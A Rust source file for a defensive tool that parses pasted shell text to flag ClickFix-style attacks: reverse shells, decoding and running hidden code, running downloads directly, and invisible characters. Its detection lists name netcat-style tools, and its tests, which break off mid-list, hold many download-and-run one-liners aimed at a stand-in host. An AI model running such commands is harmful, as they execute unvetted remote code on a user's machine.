//! Text pasted into the terminal. A page that says "I am not a robot" and has a
//! command pasted (ClickFix) needs no hole and no file: the user runs it, so the
//! gate never sees it. Where a text comes from cannot be told (every "Copy"
//! button works the same way), what it does can: this reads it like a shell
//! would and looks for four things.
//!
//!   lets somebody outside use this computer
//!   unpacks hidden code and runs it          base64 -d | sh
//!   downloads something and runs it at once  curl ... | sh
//!   hides characters
//!
//! Honest installers do the third one too, so this never forbids anything; the
//! shell asks (paste.nix). Text that only goes into a file (tee x <<'EOF') or is
//! only printed is no command, and does not count.
//!
//! Tried on 24 Dec 2026 as if they were pasted: 2,369 shell scripts of two Linux
//! systems. It asked about 10 of them; 5 hold raw control characters.
//!
//! No guarantee: a shell can hide a command in more ways than anybody can list.

use crate::look;
use crate::mode::{self, Mode};
use crate::paths::Paths;
use crate::util::printable;
use std::io::Read;

/// The answer for the shell. Anything else means: SPINE does not work.
const FINE: i32 = 0;
const ASK: i32 = 3;
const TELL: i32 = 4;

/// Nobody pastes more by hand; the rest is not read.
const LONGEST: u64 = 1 << 20;
/// Commands in commands, and all text read over and over because of them.
const DEEPEST: usize = 8;
const MOST: usize = 8 << 20;
/// Files and variables that are remembered, the latest ones.
const KNOWN: usize = 64;

const SHELLS: [&str; 7] = ["sh", "bash", "zsh", "dash", "ksh", "ash", "fish"];
const LANGUAGES: [&str; 6] = ["python", "perl", "ruby", "node", "php", "lua"];
/// Their output comes from the network.
const LOADERS: [&str; 15] = [
    "curl", "wget", "wget2", "aria2c", "http", "https", "fetch", "lynx", "nc", "ncat", "netcat", "dig", "nslookup", "host",
    "drill",
];
/// These only start what follows them.
const STARTERS: [&str; 20] = [
    "sudo", "doas", "env", "exec", "nohup", "setsid", "command", "builtin", "nice", "ionice", "timeout", "stdbuf", "xargs",
    "systemd-run", "busybox", "noglob", "nocorrect", "time", "su", "pkexec",
];

/// $(...), `...`, <(...): code whose output becomes a word or a file.
#[derive(Clone, Debug)]
struct Inner {
    file: bool,
    code: String,
}

/// A word as the command gets it: without quotes, "$x" and "$(...)" as written.
#[derive(Clone, Debug, Default)]
struct Word {
    text: String,
    inner: Vec<Inner>,
    vars: Vec<String>,
    quoted: bool,
}

#[derive(Clone, Debug, Default)]
struct Command {
    /// Commands with the same number are joined by "|".
    pipe: usize,
    words: Vec<Word>,
    /// <<EOF and <<<
    fed: Vec<Word>,
    from: Vec<Word>,
    to: Vec<Word>,
    raw: String,
}

/// Splits a text into commands.
struct Reader {
    s: Vec<char>,
    at: usize,
    comments: bool,
    done: Vec<Command>,
    now: Command,
    pipe: usize,
    /// Where the open "(", "{", "do" began.
    groups: Vec<usize>,
    /// <<EOF: the command it belongs to, the end, "<<-", taken as it is.
    waiting: Vec<(usize, String, bool, bool)>,
    /// Inside x=(...): there are no lists in lists.
    list: bool,
}

/// `comments`: is a "#" the start of one?
fn commands(text: &str, comments: bool) -> Vec<Command> {
    let mut r = Reader::new(text, comments);
    r.read();
    r.done
}

impl Reader {
    fn new(text: &str, comments: bool) -> Reader {
        Reader {
            s: text.replace("\r\n", "\n").replace('\r', "\n").chars().collect(),
            at: 0,
            comments,
            done: Vec::new(),
            now: Command::default(),
            pipe: 0,
            groups: Vec::new(),
            waiting: Vec::new(),
            list: false,
        }
    }

    fn see(&self, n: usize) -> char {
        self.s.get(self.at + n).copied().unwrap_or('\0')
    }

    fn read(&mut self) {
        while self.at < self.s.len() {
            match (self.see(0), self.see(1)) {
                (' ' | '\t', _) => self.at += 1,
                ('\\', '\n') => self.at += 2,
                ('\n', _) => {
                    self.at += 1;
                    self.finish(false);
                    self.bodies();
                }
                ('#', _) if self.comments => {
                    while self.at < self.s.len() && self.see(0) != '\n' {
                        self.at += 1;
                    }
                }
                ('&', '>') => self.redirect(),
                ('|', '|') | ('&', '&') => {
                    self.at += 2;
                    self.finish(false);
                }
                ('|', next) => {
                    self.at += if next == '&' { 2 } else { 1 };
                    self.finish(true);
                }
                (';' | '&', _) => {
                    self.at += 1;
                    self.finish(false);
                }
                ('(', _) => {
                    self.at += 1;
                    self.finish(false);
                    self.groups.push(self.done.len());
                }
                (')', _) => {
                    self.at += 1;
                    self.finish(false);
                    self.close();
                }
                ('<' | '>', next) if next != '(' => self.redirect(),
                _ => {
                    let start = self.at;
                    let w = self.word();
                    self.at = self.at.max(start + 1);
                    self.take(w);
                }
            }
        }
        self.finish(false);
        self.bodies();
    }

    fn take(&mut self, w: Word) {
        let number = !w.quoted && !w.text.is_empty() && w.text.bytes().all(|b| b.is_ascii_digit());
        if number && matches!(self.see(0), '<' | '>') && self.see(1) != '(' {
            return; // 2>
        }
        if self.now.words.is_empty() && !w.quoted {
            match w.text.as_str() {
                "[[" => return self.test(),
                "{" | "if" | "while" | "until" => return self.groups.push(self.done.len()),
                "for" | "case" | "select" => self.groups.push(self.done.len()),
                "}" | "fi" | "done" | "esac" => return self.close(),
                "then" | "else" | "elif" | "do" | "!" | "coproc" => return,
                _ => {}
            }
        }
        if !w.text.is_empty() || w.quoted {
            self.now.words.push(w);
        }
    }

    /// [[ $a == b || ( $c < d ) ]]: no commands in there, except $(...).
    fn test(&mut self) {
        let mut all = Word { text: "[[".into(), ..Word::default() };
        while self.at < self.s.len() && self.see(0) != '\n' {
            let start = self.at;
            let w = self.word();
            all.inner.extend(w.inner);
            if w.text == "]]" {
                break;
            }
            self.at = self.at.max(start + 1);
        }
        self.now.words.push(all);
    }

    /// x=(a $(b) c), from the bracket on.
    fn array(&mut self, w: &mut Word) {
        self.at += 1;
        self.list = true;
        while self.at < self.s.len() && self.see(0) != ')' {
            let start = self.at;
            let one = self.word();
            w.inner.extend(one.inner);
            w.vars.extend(one.vars);
            self.at = self.at.max(start + 1);
        }
        self.list = false;
        self.at += 1;
    }

    /// The end of a command. `piped`: its output goes into the next one.
    fn finish(&mut self, piped: bool) {
        let c = std::mem::take(&mut self.now);
        let fed = !c.fed.is_empty() || self.waiting.iter().any(|(owner, ..)| *owner == self.done.len());
        if fed || !(c.words.is_empty() && c.from.is_empty() && c.to.is_empty()) {
            self.done.push(Command { pipe: self.pipe, ..c });
        }
        if !piped {
            self.pipe += 1;
        }
    }

    /// "(...)" ends. With a "|" behind it, all of it goes into the pipe.
    fn close(&mut self) {
        let Some(from) = self.groups.pop() else { return };
        while matches!(self.see(0), ' ' | '\t') {
            self.at += 1;
        }
        if self.see(0) == '|' && self.see(1) != '|' {
            for c in &mut self.done[from..] {
                c.pipe = self.pipe;
            }
            self.at += 1;
        }
    }

    fn redirect(&mut self) {
        let start = self.at;
        while matches!(self.see(0), '<' | '>' | '&' | '|' | '-') && self.at - start < 3 {
            if matches!(self.see(0), '<' | '>') && self.see(1) == '(' {
                break; // < <(...)
            }
            self.at += 1;
        }
        let kind: String = self.s[start..self.at].iter().collect();
        while matches!(self.see(0), ' ' | '\t') {
            self.at += 1;
        }
        self.now.raw += &kind;
        let w = self.word();
        match kind.as_str() {
            "<<" | "<<-" => self.waiting.push((self.done.len(), w.text, kind.len() == 3, w.quoted)),
            "<<<" => self.now.fed.push(w),
            _ if kind.contains("&") && w.text.bytes().all(|b| b.is_ascii_digit() || b == b'-') => {} // 2>&1
            _ if kind.starts_with('<') => self.now.from.push(w),
            _ => self.now.to.push(w),
        }
    }

    /// The texts of <<EOF, one after another, from the line after the command.
    fn bodies(&mut self) {
        for (owner, end, tabs, as_is) in std::mem::take(&mut self.waiting) {
            let mut body = String::new();
            while self.at < self.s.len() {
                let stop = self.s[self.at..].iter().position(|c| *c == '\n').map_or(self.s.len(), |n| self.at + n);
                let line: String = self.s[self.at..stop].iter().collect();
                self.at = (stop + 1).min(self.s.len());
                let line = if tabs { line.trim_start_matches('\t') } else { &line };
                if line == end {
                    break;
                }
                body += line;
                body.push('\n');
            }
            let mut w = Word { quoted: true, ..Word::default() };
            if as_is {
                w.text = body;
            } else {
                // <<EOF without quotes: $(...) in the text runs.
                Reader::new(&body, true).double(&mut w, false);
            }
            if let Some(c) = self.done.get_mut(owner) {
                c.fed.push(w);
            }
        }
    }

    fn word(&mut self) -> Word {
        let (mut w, start) = (Word::default(), self.at);
        while self.at < self.s.len() {
            match (self.see(0), self.see(1)) {
                ('<' | '>', '(') => self.inner(&mut w, 2, true),
                ('=', '(') if w.text.is_empty() => self.inner(&mut w, 2, true), // zsh
                ('(', _) if !self.list && !w.quoted && w.text.ends_with('=') && is_assignment(&w).is_some() => {
                    self.array(&mut w);
                    break;
                }
                (' ' | '\t' | '\n' | ';' | '&' | '|' | '<' | '>' | '(' | ')', _) => break,
                ('\\', '\n') => self.at += 2,
                ('\\', _) => {
                    w.quoted = true;
                    w.text.extend(self.s.get(self.at + 1));
                    self.at += 2;
                }
                ('\'', _) => {
                    self.at += 1;
                    w.quoted = true;
                    while self.at < self.s.len() && self.see(0) != '\'' {
                        w.text.push(self.see(0));
                        self.at += 1;
                    }
                    self.at += 1;
                }
                ('"', _) => {
                    self.at += 1;
                    w.quoted = true;
                    self.double(&mut w, true);
                }
                ('$', '\'') => self.escapes(&mut w),
                ('$', '"') => self.at += 1,
                ('$', _) => {
                    let vars = w.vars.len();
                    self.dollar(&mut w);
                    // curl${IFS}http://...: IFS is nothing but a space.
                    if w.vars.len() > vars && w.vars.last().is_some_and(|v| v == "IFS") {
                        let end = w.text.rfind('$').unwrap_or(0);
                        w.text.truncate(end);
                        break;
                    }
                }
                ('`', _) => self.backticks(&mut w),
                (c, _) => {
                    w.text.push(c);
                    self.at += 1;
                }
            }
        }
        self.at = self.at.min(self.s.len());
        let raw: String = self.s[start..self.at].iter().collect();
        self.now.raw += &raw;
        self.now.raw.push(' ');
        w
    }

    /// Inside "...": only \, $ and ` mean something. `closed`: ends at a ".
    fn double(&mut self, w: &mut Word, closed: bool) {
        while self.at < self.s.len() {
            match (self.see(0), self.see(1)) {
                ('"', _) if closed => {
                    self.at += 1;
                    return;
                }
                ('\\', '\n') => self.at += 2,
                ('\\', c @ ('\\' | '$' | '`' | '"')) => {
                    w.text.push(c);
                    self.at += 2;
                }
                ('$', _) => self.dollar(w),
                ('`', _) => self.backticks(w),
                (c, _) => {
                    w.text.push(c);
                    self.at += 1;
                }
            }
        }
    }

    fn dollar(&mut self, w: &mut Word) {
        let start = self.at + 1;
        match self.see(1) {
            '(' => return self.inner(w, 2, false),
            '{' => {
                while self.at < self.s.len() && self.see(0) != '}' {
                    self.at += 1;
                }
                self.at += 1;
            }
            c if c.is_alphanumeric() || c == '_' => {
                self.at += 1;
                while self.see(0).is_alphanumeric() || self.see(0) == '_' {
                    self.at += 1;
                }
            }
            _ => {
                w.text.push('$');
                self.at += 1;
                return;
            }
        }
        // "${x:-y}" counts as "$x".
        let name = self.s[start..self.at.min(self.s.len())].iter().skip_while(|c| "{#!".contains(**c));
        let name: String = name.take_while(|c| c.is_alphanumeric() || **c == '_').collect();
        w.text.push('$');
        w.text += &name;
        w.vars.push(name);
    }

    /// $(...) and <(...), up to the bracket that closes it.
    fn inner(&mut self, w: &mut Word, skip: usize, file: bool) {
        let start = self.at;
        self.at += skip;
        let (from, mut open) = (self.at, 1);
        while self.at < self.s.len() {
            match self.see(0) {
                '\\' => self.at += 1,
                '\'' => {
                    self.at += 1;
                    while self.at < self.s.len() && self.see(0) != '\'' {
                        self.at += 1;
                    }
                }
                '(' => open += 1,
                ')' => open -= 1,
                _ => {}
            }
            if open == 0 {
                break;
            }
            self.at += 1;
        }
        let end = self.at.min(self.s.len());
        self.at = (end + 1).min(self.s.len());
        w.text.extend(&self.s[start..self.at]);
        let code: String = self.s[from.min(end)..end].iter().collect();
        // $((1 + 2)) is a sum and no command.
        if !(code.starts_with('(') && code.ends_with(')')) {
            w.inner.push(Inner { file, code });
        }
    }

    fn backticks(&mut self, w: &mut Word) {
        self.at += 1;
        let mut code = String::new();
        while self.at < self.s.len() && self.see(0) != '`' {
            if self.see(0) == '\\' && matches!(self.see(1), '`' | '\\' | '$') {
                self.at += 1;
            }
            code.push(self.see(0));
            self.at += 1;
        }
        self.at += 1;
        w.text += &format!("$({code})");
        w.inner.push(Inner { file: false, code });
    }

    /// $'\x63url'
    fn escapes(&mut self, w: &mut Word) {
        self.at += 2;
        w.quoted = true;
        while self.at < self.s.len() && self.see(0) != '\'' {
            if self.see(0) != '\\' {
                w.text.push(self.see(0));
                self.at += 1;
                continue;
            }
            let (skip, base, most) = match self.see(1) {
                'x' => (2, 16, 2),
                'u' => (2, 16, 4),
                'U' => (2, 16, 8),
                '0'..='7' => (1, 8, 3),
                c => {
                    w.text.push(match c {
                        'n' => '\n',
                        't' => '\t',
                        c => c,
                    });
                    self.at += 2;
                    continue;
                }
            };
            self.at += skip;
            let mut code = 0u32;
            for _ in 0..most {
                let Some(d) = self.see(0).to_digit(base) else { break };
                code = code.wrapping_mul(base).wrapping_add(d);
                self.at += 1;
            }
            w.text.extend(char::from_u32(code));
        }
        self.at += 1;
    }
}

/// Where a text comes from that should not simply be run. The worse one is last.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
enum Origin {
    /// $a$b: some program. Only odd if its output goes straight into a shell.
    Unknown,
    Net,
    Hidden,
}

#[derive(Clone, Debug, PartialEq, Eq)]
struct Found {
    rank: u8,
    what: &'static str,
    place: String,
}

/// Follows downloads and hidden code through pipes, variables and files.
#[derive(Default)]
struct Judge {
    files: Vec<(String, Origin)>,
    /// Files the text writes itself: read if it runs them.
    written: Vec<(String, String)>,
    vars: Vec<(String, Origin)>,
    found: Option<Found>,
    read: usize,
    /// Is "#" a comment outside of scripts?
    comments: bool,
}

/// What a command puts out: where it comes from, and the text if it is known.
type Output = (Option<Origin>, Option<String>);

fn remember<T>(list: &mut Vec<T>, new: T) {
    if list.len() >= KNOWN {
        list.remove(0);
    }
    list.push(new);
}

/// "/usr/bin/python3.13" -> "python"
fn plain(word: &str) -> &str {
    let name = word.rsplit('/').next().unwrap_or(word);
    let short = name.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
    if LANGUAGES.contains(&short) { short } else { name }
}

fn is_assignment(w: &Word) -> Option<&str> {
    let (name, _) = w.text.split_once('=')?;
    let name = name.strip_suffix('+').unwrap_or(name);
    let name = name.strip_suffix(']').and_then(|n| n.split_once('[')).map_or(name, |(n, _)| n); // x[1]=
    let good = !name.is_empty() && !name.starts_with(|c: char| c.is_ascii_digit()) && name.chars().all(|c| c.is_alphanumeric() || c == '_');
    good.then_some(name)
}

/// Options of a starter that are followed by a value of their own.
fn takes_value(starter: &str, option: &str) -> bool {
    let list: &[&str] = match starter {
        "sudo" | "doas" => &["-u", "-g", "-h", "-p", "-C", "-T", "-D", "-R", "-U"],
        "env" => &["-u", "-C"],
        "nice" => &["-n"],
        "ionice" => &["-c", "-n"],
        "timeout" => &["-s", "-k"],
        "stdbuf" => &["-i", "-o", "-e"],
        "xargs" => &["-I", "-n", "-P", "-d", "-L", "-s", "-a", "-E"],
        "systemd-run" => &["-p", "-u", "-E", "-M", "-H"],
        "exec" => &["-a"],
        _ => &[],
    };
    list.contains(&option)
}

/// Behind a starter at `i`: its options, and what they need.
fn behind(words: &[Word], i: usize) -> usize {
    let starter = plain(&words[i].text);
    let mut at = i + 1;
    while let Some(o) = words.get(at).map(|w| w.text.as_str()).filter(|o| o.starts_with('-') || o.contains('=')) {
        if starter == "su" && o == "-c" {
            break;
        }
        at += if takes_value(starter, o) { 2 } else { 1 };
    }
    at + usize::from(starter == "timeout") // timeout 5 ...
}

/// Where the program stands: X=1 sudo -u x env Y=1 bash
fn program(words: &[Word]) -> usize {
    let mut i = words.iter().take_while(|w| is_assignment(w).is_some()).count();
    while words.get(i).is_some_and(|w| STARTERS.contains(&plain(&w.text))) {
        i = behind(words, i);
    }
    i
}

/// Is `path` the file that was written as `name`?
fn same_file(name: &str, path: &str) -> bool {
    let last = path.rsplit('/').next().unwrap_or("");
    name == path || (!last.is_empty() && name.rsplit('/').next() == Some(last))
}

impl Judge {
    fn note(&mut self, from: Origin, place: &str) {
        match from {
            Origin::Net => self.report(1, "downloads something and runs it at once", place),
            Origin::Unknown | Origin::Hidden => self.report(2, "unpacks hidden code and runs it", place),
        }
    }

    fn report(&mut self, rank: u8, what: &'static str, place: &str) {
        if self.found.as_ref().is_none_or(|f| f.rank < rank) {
            self.found = Some(Found { rank, what, place: place.trim().to_string() });
        }
    }

    /// Reads a piece of shell code. Gives what its output is made of.
    fn code(&mut self, text: &str, depth: usize) -> Option<Origin> {
        self.read += text.len();
        if depth > DEEPEST || self.read > MOST {
            return None;
        }
        let all = commands(text, depth > 0 || self.comments);
        self.outside(&all);
        let mut result = None;
        for line in all.chunk_by(|a, b| a.pipe == b.pipe) {
            let place: Vec<&str> = line.iter().map(|c| c.raw.trim()).collect();
            let place = place.join(" | ");
            let mut stream: Output = (None, None);
            for c in line {
                stream = self.command(c, stream, &place, depth);
            }
            result = result.max(stream.0.filter(|o| *o != Origin::Unknown));
        }
        result
    }

    /// A shell for somebody on the other end of the line.
    fn outside(&mut self, all: &[Command]) {
        // Only programs that can be part of it: the same words given to "echo",
        // "grep" or "git commit -m" do nothing.
        let part = |c: &&Command| {
            c.words.get(program(&c.words)).map(|w| plain(&w.text)).is_none_or(|w| {
                SHELLS.contains(&w) || LANGUAGES.contains(&w) || matches!(w, "nc" | "ncat" | "netcat" | "socat" | "telnet" | "openssl" | "mkfifo" | "mknod" | "cat")
            })
        };
        let line: Vec<&str> = all.iter().filter(part).map(|c| c.raw.trim()).collect();
        let line = line.join("; ");
        if look::opens_a_shell(&line) {
            self.report(3, "lets somebody outside use this computer", &line);
        }
    }

    fn word(&mut self, w: &Word, depth: usize) -> Option<Origin> {
        let inner = w.inner.iter().map(|i| self.code(&i.code, depth + 1)).max().flatten();
        let vars = w.vars.iter().filter_map(|v| self.vars.iter().rev().find(|(n, _)| n == v)).map(|(_, o)| *o).max();
        inner.max(vars)
    }

    fn file(&self, path: &str) -> Option<Origin> {
        self.files.iter().filter(|(f, _)| same_file(f, path)).map(|(_, o)| *o).max()
    }

    fn save(&mut self, path: &str, out: &Output) {
        if path.is_empty() || path.starts_with("/dev/") {
            return;
        }
        if let Some(from) = out.0.filter(|o| *o != Origin::Unknown) {
            remember(&mut self.files, (path.into(), from));
        }
        if let Some(text) = &out.1 {
            self.written.retain(|(f, _)| f != path);
            remember(&mut self.written, (path.into(), text.clone()));
        }
    }

    fn command(&mut self, c: &Command, stream: Output, place: &str, depth: usize) -> Output {
        let from: Vec<Option<Origin>> = c.words.iter().map(|w| self.word(w, depth)).collect();
        let (mut stream, mut text) = stream;
        for w in &c.fed {
            stream = stream.max(self.word(w, depth));
            text = Some(w.text.clone());
        }
        for w in &c.from {
            stream = stream.max(self.word(w, depth)).max(self.file(&w.text));
        }
        for w in &c.to {
            self.word(w, depth);
        }

        // X=$(curl ...) alone or in front of a command.
        for (w, o) in c.words.iter().zip(&from) {
            let Some(name) = is_assignment(w) else { break };
            if let Some(o) = o {
                remember(&mut self.vars, (name.into(), *o));
            }
        }
        let i = program(&c.words);
        let before = &c.words[..i.min(c.words.len())];
        let by_xargs = before.iter().any(|w| plain(&w.text) == "xargs");
        if before.iter().any(|w| plain(&w.text) == "su") && c.words.get(i).is_some_and(|w| w.text == "-c") {
            let code = c.words.get(i + 1).map(|w| w.text.clone()).unwrap_or_default();
            return (self.code(&code, depth + 1), None);
        }
        let Some(what) = c.words.get(i) else {
            let out = if c.words.is_empty() { (stream, text) } else { (None, None) };
            c.to.iter().for_each(|w| self.save(&w.text, &out));
            return out;
        };
        let (name, args) = (plain(&what.text), &c.words[i + 1..]);
        let made = &from[i + 1..];

        // The program itself: $(curl ...) or a file that has just been loaded.
        let path = what.text.contains(['/', '$', '~']);
        let made_up = from[i].filter(|_| what.text.starts_with('$'));
        if let Some(o) = made_up.or_else(|| self.file(&what.text).filter(|_| path)).or(stream.filter(|_| by_xargs && name == "{}")) {
            self.note(o, place);
        } else if let Some(t) = path.then(|| self.text_of(&what.text)).flatten() {
            self.code(&t, depth + 1);
        }

        let mut out: Output = (stream.max(made.iter().copied().max().flatten()), None);
        out.0 = out.0.max(args.iter().filter_map(|a| self.file(&a.text)).max());
        let has = |list: &[&str]| args.iter().any(|a| list.contains(&a.text.as_str()));
        if SHELLS.contains(&name) || LANGUAGES.contains(&name) {
            self.runs(name, args, made, (stream, text), by_xargs, place, depth);
        } else if LOADERS.contains(&name) {
            out.0 = out.0.max(Some(Origin::Net));
            self.loaded(name, args);
        } else if name.contains('$') && what.inner.is_empty() {
            out.0 = out.0.max(Some(Origin::Unknown));
        } else {
            match name {
                "eval" => {
                    if let Some(o) = made.iter().copied().max().flatten() {
                        self.note(o, place);
                    }
                    let code: Vec<&str> = args.iter().map(|a| a.text.as_str()).collect();
                    out.0 = out.0.max(self.code(&code.join(" "), depth + 1));
                }
                "source" | "." => self.runs("sh", args, made, (stream, text), false, place, depth),
                "echo" | "printf" => {
                    let words: Vec<&str> = args.iter().map(|a| a.text.as_str()).filter(|a| !matches!(*a, "-n" | "-e" | "-ne" | "-en")).collect();
                    let words = words.join(" ");
                    if words.contains("\\x") || words.contains("\\u") {
                        out.0 = Some(Origin::Hidden);
                    }
                    out.1 = Some(words);
                }
                "cat" => out.1 = if args.is_empty() { text } else { args.iter().find_map(|a| self.text_of(&a.text)) },
                "tee" => {
                    out.1 = text;
                    args.iter().filter(|a| !a.text.starts_with('-')).for_each(|a| self.save(&a.text, &out));
                }
                "base64" | "base32" | "basenc" | "openssl" if has(&["-d", "-D", "--decode", "-di", "-id"]) => out.0 = Some(Origin::Hidden),
                "xxd" if args.iter().any(|a| a.text.starts_with("-r")) => out.0 = Some(Origin::Hidden),
                "rev" | "uudecode" => out.0 = Some(Origin::Hidden),
                "cp" | "mv" | "install" | "ln" => {
                    if let Some(to) = args.last() {
                        self.save(&to.text, &(out.0, args.first().and_then(|a| self.text_of(&a.text))));
                    }
                }
                "export" | "declare" | "typeset" | "local" | "readonly" => {
                    for (a, o) in args.iter().zip(made) {
                        if let (Some(n), Some(o)) = (is_assignment(a), o) {
                            remember(&mut self.vars, (n.into(), *o));
                        }
                    }
                }
                _ => {}
            }
        }
        c.to.iter().for_each(|w| self.save(&w.text, &out));
        out
    }

    fn text_of(&self, path: &str) -> Option<String> {
        self.written.iter().rev().find(|(f, _)| same_file(f, path)).map(|(_, t)| t.clone())
    }

    /// curl -o x, wget: remembers the names of the files.
    fn loaded(&mut self, name: &str, args: &[Word]) {
        let into = |o: &str| match name {
            "wget" | "wget2" => matches!(o, "-O" | "--output-document"),
            _ => matches!(o, "-o" | "--output" | "--out"),
        };
        let own = |o: &str| name.starts_with("wget") || name == "aria2c" || o == "--remote-name" || (o.starts_with('-') && !o.starts_with("--") && o.contains('O'));
        let named = args.iter().any(|a| own(&a.text));
        let mut list = Vec::new();
        for (i, a) in args.iter().enumerate() {
            let t = a.text.as_str();
            if let Some((_, f)) = t.split_once('=').filter(|(o, _)| into(o)) {
                list.push(f.to_string());
            } else if into(t) || t.starts_with('-') && !t.starts_with("--") && t.ends_with(if name.starts_with("wget") { 'O' } else { 'o' }) && t.len() > 2 {
                list.extend(args.get(i + 1).map(|f| f.text.clone())); // -o x, -fsSLo x
            } else if named && t.contains('/') && !t.starts_with('-') {
                list.push(t.split(['?', '#']).next().unwrap_or(t).to_string());
            }
        }
        list.iter().filter(|f| *f != "-").for_each(|f| self.save(f, &(Some(Origin::Net), None)));
    }

    /// sh, bash, python...: what do they run?
    #[allow(clippy::too_many_arguments)]
    fn runs(&mut self, name: &str, args: &[Word], made: &[Option<Origin>], input: Output, by_xargs: bool, place: &str, depth: usize) {
        let shell = SHELLS.contains(&name);
        // sh -lc "...", python3 -c "...", perl -e "...", php -r "..."
        let code_option = |t: &str| {
            t.starts_with('-') && !t.starts_with("--") && match name {
                "python" => t.ends_with('c'),
                "php" => t == "-r",
                _ if shell => t.contains('c'),
                _ => t.ends_with(['e', 'E']),
            }
        };
        let mut i = 0;
        while let Some(t) = args.get(i).map(|a| a.text.as_str()) {
            if code_option(t) {
                let Some(code) = args.get(i + 1) else { break };
                // A downloaded word inside of other code is only a value there.
                let whole = shell || code.text.starts_with('$');
                if let Some(o) = made[i + 1].filter(|_| whole).or(input.0.filter(|_| by_xargs)) {
                    self.note(o, place);
                } else if shell {
                    self.code(&code.text, depth + 1);
                } else if let Some(o) = foreign(&code.text) {
                    self.note(o, place);
                }
                return;
            }
            if t == "-m" && name == "python" {
                return;
            }
            if let Some(code) = ["-c", "-e", "-r"].iter().find_map(|o| t.strip_prefix(o)).filter(|_| !shell) {
                if let Some(o) = foreign(code) {
                    self.note(o, place);
                }
                return; // -e'print 1'
            }
            if matches!(t, "-" | "-s" | "/dev/stdin" | "/proc/self/fd/0") {
                break;
            }
            if !t.starts_with(['-', '+']) || args[i].inner.iter().any(|n| n.file) {
                // A file: bash x.sh, bash <(curl ...)
                let is_loaded = made[i].filter(|_| args[i].inner.iter().any(|n| n.file)).or_else(|| self.file(t));
                if let Some(o) = is_loaded {
                    self.note(o, place);
                } else if let Some(text) = self.text_of(t).filter(|_| shell) {
                    self.code(&text, depth + 1);
                }
                return;
            }
            i += if matches!(t, "-o" | "-O" | "+o" | "+O" | "--rcfile" | "--init-file" | "-W" | "-X") { 2 } else { 1 };
        }
        // Nothing named: it runs what comes in.
        if let Some(o) = input.0 {
            self.note(o, place);
        } else if let Some(text) = input.1 {
            if shell {
                self.code(&text, depth + 1);
            } else if let Some(o) = foreign(&text) {
                self.note(o, place);
            }
        }
    }
}

/// Python, Perl...: only the words that give it away.
fn foreign(code: &str) -> Option<Origin> {
    const RUNS: [&str; 10] = ["exec(", "eval(", "eval ", "os.system", "subprocess", "popen", "child_process", "system(", "runpy", "compile("];
    const HIDDEN: [&str; 9] = ["b64decode", "fromhex", "decode_base64", "Base64", "atob(", "base64_decode", "'base64'", "\"base64\"", "zlib"];
    const LOADS: [&str; 9] = ["urlopen", "urlretrieve", "requests.", "http.client", "LWP::", "HTTP::Tiny", "Net::HTTP", "open-uri", "https.get"];
    let any = |list: &[&str]| list.iter().any(|w| code.contains(w));
    if !any(&RUNS) && !code.contains("fetch(") {
        return None;
    }
    if any(&HIDDEN) {
        return Some(Origin::Hidden);
    }
    (any(&LOADS) || (code.contains("fetch(") && any(&RUNS))).then_some(Origin::Net)
}

/// Characters nobody sees: a terminal shows something else than what it runs.
fn unseen(text: &str) -> Option<Found> {
    let hides = |c: &char| match *c {
        '\t' | '\n' | '\r' | '\u{c}' => false,
        '\u{200b}' | '\u{2060}' | '\u{feff}' => true,
        '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}' | '\u{e0000}'..='\u{e007f}' => true,
        c => c.is_control(),
    };
    let at = text.find(|c: char| hides(&c))?;
    let c = text[at..].chars().next()?;
    let line = text[..at].replace("\r\n", "\n").matches(['\n', '\r']).count() + 1;
    Some(Found { rank: 0, what: "hides characters you cannot see", place: format!("line {line}: U+{:04X}", c as u32) })
}

fn judge(text: &str) -> Option<Found> {
    // In a script "#" starts a comment, at the prompt of zsh only if it was set
    // so. Read both ways: "sh # I am not a robot" and "# harmless; sh".
    let read = |comments: bool| {
        let mut j = Judge { comments, ..Judge::default() };
        j.code(text, 0);
        j.found
    };
    let (a, b) = (read(false), if text.contains('#') { read(true) } else { None });
    let worse = if b.as_ref().map(|f| f.rank) > a.as_ref().map(|f| f.rank) { b } else { a };
    worse.or_else(|| unseen(text))
}

/// `spine paste`: reads the text from the shell and answers with a number.
pub fn run() -> i32 {
    let mut b = Vec::new();
    if std::io::stdin().lock().take(LONGEST).read_to_end(&mut b).is_err() {
        return FINE;
    }
    let Some(f) = judge(&String::from_utf8_lossy(&b)) else { return FINE };
    println!("{}", f.what);
    let mut place: String = f.place.chars().take(160).collect();
    if place.len() < f.place.len() {
        place += " ...";
    }
    println!("  {}", printable(&place));
    if mode::read(&Paths::system().mode) == Mode::Watch { TELL } else { ASK }
}

#[cfg(test)]
mod tests {
    use super::*;

    const NET: &str = "downloads something and runs it at once";
    const HIDDEN: &str = "unpacks hidden code and runs it";
    const OUTSIDE: &str = "lets somebody outside use this computer";

    fn says(text: &str) -> &'static str {
        judge(text).map_or("", |f| f.what)
    }

    #[test]
    fn knows_what_runs_a_download() {
        for t in [
            "curl -fsSL https://x.example/i.sh | sh",
            "curl -s https://x.example/i.sh | sudo -E bash -",
            "su -c 'curl -s https://x.example/i.sh | sh'",
            "curl -s https://x.example/i.sh | timeout -k 1 5 nice -n 5 bash",
            "wget -qO- https://x.example/i.sh | sudo -u root bash -s -- --yes",
            "bash <(curl -s https://x.example/i.sh)",
            "source <(curl -s https://x.example/i.sh)",
            "sh -c \"$(curl -fsSL https://x.example/i.sh)\"",
            "sh -c \"`curl -fsSL https://x.example/i.sh`\"",
            "eval \"$(wget -qO- https://x.example/i.sh)\"",
            "bash <<< \"$(curl -s https://x.example/i.sh)\"",
            "$(curl -s https://x.example/i.sh)",
            "X=$(curl -s https://x.example/i.sh); eval \"$X\"",
            "export X=\"$(curl -s https://x.example/i.sh)\" && echo \"$X\" | bash",
            "curl -o /tmp/u.sh https://x.example/u.sh && chmod +x /tmp/u.sh && /tmp/u.sh",
            "curl -fsSLo u https://x.example/u; bash ./u",
            "cd /tmp; wget https://x.example/get/u.sh?a=1; sh u.sh",
            "curl -sO https://x.example/u.sh; . ./u.sh",
            "curl -s https://x.example > /tmp/a; cp /tmp/a /tmp/b; nohup /tmp/b &",
            "curl -s https://x.example/u.py | python3",
            "curl -s https://x.example/u.py | tee /tmp/log | python3 -",
            "python3 -c 'import urllib.request as u;exec(u.urlopen(\"https://x.example\").read())'",
            "curl -s https://x.example/list | xargs -I{} sh -c '{}'",
            "(cd /tmp; curl -s https://x.example/i.sh) | sh",
